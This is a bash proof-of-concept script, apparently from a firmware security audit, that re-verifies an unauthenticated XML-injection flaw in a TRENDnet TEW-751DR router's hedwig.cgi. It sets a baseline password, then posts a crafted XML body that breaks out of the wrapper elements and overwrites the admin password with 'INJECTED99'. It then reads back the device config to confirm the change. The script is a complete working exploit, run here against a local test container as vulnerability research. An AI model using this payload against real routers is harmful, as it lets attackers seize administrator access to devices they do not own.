#!/bin/bash
# FIND-0005 re-verify: hedwig.cgi unauthenticated xmldb write via postxml XML injection
# Run on fw106 host. Target: tew751dr-k2 container.
set -u
IP=$(docker inspect tew751dr-k2 --format '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}')
echo "[*] container IP: $IP"
exec_in() { docker exec tew751dr-k2 sh -c "$1"; }

echo "=== [0] baseline: set known admin password MARKER123 ==="
exec_in 'xmldbc -s /device/account/entry:1/password MARKER123; sleep 1; echo -n "xmldb password: "; xmldbc -g /device/account/entry:1/password; echo -n "/var/passwd: "; cat /var/passwd'

echo
echo "=== [1] send hedwig.cgi XML-injection payload (unauthenticated) ==="
# postxml closes the auto-wrapped elements and injects root-level config nodes,
# then reopens matching tags so the auto-appended closers stay balanced.
read -r -d '' BODY <<'EOF'
<postxml></k2attk></session></runtime></wrgnd24_trendnet_tew751dr><wrgnd24_trendnet_tew751dr><device><account><entry:1><name>admin</name><password>INJECTED99</password></entry:1></account></device><runtime><injcanary>K2XMLPWN</injcanary><session><k2attk>
EOF
printf '%s' "$BODY" > /tmp/k2_hedwig_body.xml
echo "--- request body:"; cat /tmp/k2_hedwig_body.xml; echo
echo "--- response:"
curl -s -i -X POST "http://$IP/hedwig.cgi" \
  -H 'Content-Type: text/xml' \
  -H 'Cookie: uid=k2attk' \
  --data-binary @/tmp/k2_hedwig_body.xml
echo

echo "=== [2] post-request xmldb state ==="
exec_in 'echo -n "password node: "; xmldbc -g /device/account/entry:1/password; echo -n "canary node:  "; xmldbc -g /runtime/injcanary; echo -n "/var/passwd:    "; cat /var/passwd'
echo "[*] done"
